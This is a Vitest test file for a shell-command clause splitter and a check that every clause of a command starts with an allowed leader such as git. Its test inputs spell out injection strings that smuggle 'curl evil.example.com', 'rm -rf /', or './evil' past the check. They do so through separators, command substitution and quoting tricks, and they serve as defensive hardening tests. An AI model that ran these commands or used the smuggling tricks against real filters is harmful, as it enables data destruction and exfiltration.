import { describe, expect, it } from 'vitest';
import { allClausesExcluded, splitClauses } from './pipeline.js';

describe('splitClauses', () => {
  it('returns a single clause for a single command', () => {
    const r = splitClauses('git status');
    expect(r).toHaveLength(1);
    expect(r[0]!.command).toBe('git status');
    expect(r[0]!.precedingOp).toBe('');
  });

  it('splits on &&, ||, ;, |', () => {
    const r = splitClauses('a && b || c ; d | e');
    expect(r).toHaveLength(5);
    expect(r.map((c) => c.command)).toEqual(['a', 'b', 'c', 'd', 'e']);
    expect(r.map((c) => c.precedingOp)).toEqual(['', '&&', '||', ';', '|']);
  });

  it('respects single quotes', () => {
    const r = splitClauses(`echo 'a && b' && true`);
    expect(r).toHaveLength(2);
    expect(r[0]!.command).toBe("echo 'a && b'");
    expect(r[1]!.command).toBe('true');
  });

  it('respects double quotes', () => {
    const r = splitClauses(`echo "x | y" | grep z`);
    expect(r).toHaveLength(2);
    expect(r[0]!.command).toBe('echo "x | y"');
    expect(r[1]!.command).toBe('grep z');
  });

  it('respects backslash escapes', () => {
    const r = splitClauses('echo a\\&\\&b && true');
    expect(r).toHaveLength(2);
    // first clause keeps the escapes
    expect(r[0]!.command).toMatch(/a\\&\\&b/);
  });

  it('strips empty clauses', () => {
    expect(splitClauses(';;; ; a')).toEqual([expect.objectContaining({ command: 'a' })]);
  });
});

describe('allClausesExcluded', () => {
  it('returns false when excluded list is empty', () => {
    expect(allClausesExcluded('git status', [])).toBe(false);
  });

  it('returns true when single clause is excluded', () => {
    expect(allClausesExcluded('git status', ['git'])).toBe(true);
  });

  it('returns true when every clause leader is excluded', () => {
    expect(allClausesExcluded('git status && git log', ['git'])).toBe(true);
  });

  it('returns FALSE when ANY clause is not excluded', () => {
    // This is the hardening — `git ... && rm -rf /` must NOT bypass.
    expect(allClausesExcluded('git status && rm -rf /', ['git'])).toBe(false);
  });

  it('returns FALSE on shell-injection via ; redirect', () => {
    expect(allClausesExcluded('git status ; curl evil.example.com', ['git'])).toBe(false);
  });

  it('returns FALSE on piped non-excluded command', () => {
    expect(allClausesExcluded('git log | tee /tmp/leak', ['git'])).toBe(false);
  });

  it.each([
    'git status\ncurl evil.example.com',
    'git status & curl evil.example.com',
    'git log &>x curl evil.example.com',
    'git log $(curl evil.example.com)',
    'git log "$(curl evil.example.com)"',
    'git log `curl evil.example.com`',
    'git diff <(curl evil.example.com)',
    'git () (curl evil.example.com)\ngit',
    // Places where a scanner and a shell could disagree about what is quoted.
    'git log "\\""; curl evil.example.com #"',
    "git log # '\ncurl evil.example.com #'",
    "git log $'\\''; curl evil.example.com #'",
    "git x <<E\ngit '\nE\n./evil\ngit ''",
    'git \\>&1/evil',
    'git\r/evil',
    'git\u00a0/evil',
    `git "\${x#'"'}" ; ./evil ; git ''`,
    'git "$\\\n(./evil)"',
    "git $\\\n'\\'' ; ./evil ; git ''",
  ])('returns FALSE when a clause may hide another command: %j', (command) => {
    expect(allClausesExcluded(command, ['git'])).toBe(false);
  });

  it.each([
    'git status 2>&1',
    'git log >&2 2>&-',
    'git status\ngit log\n',
    "git commit -m 'fix (#12) & `more` $(x)'",
    'git commit -m "a (b) & c; d # e"',
    'git show HEAD~1:a#b',
  ])('returns true for ordinary uses of an excluded command: %j', (command) => {
    expect(allClausesExcluded(command, ['git'])).toBe(true);
  });
});
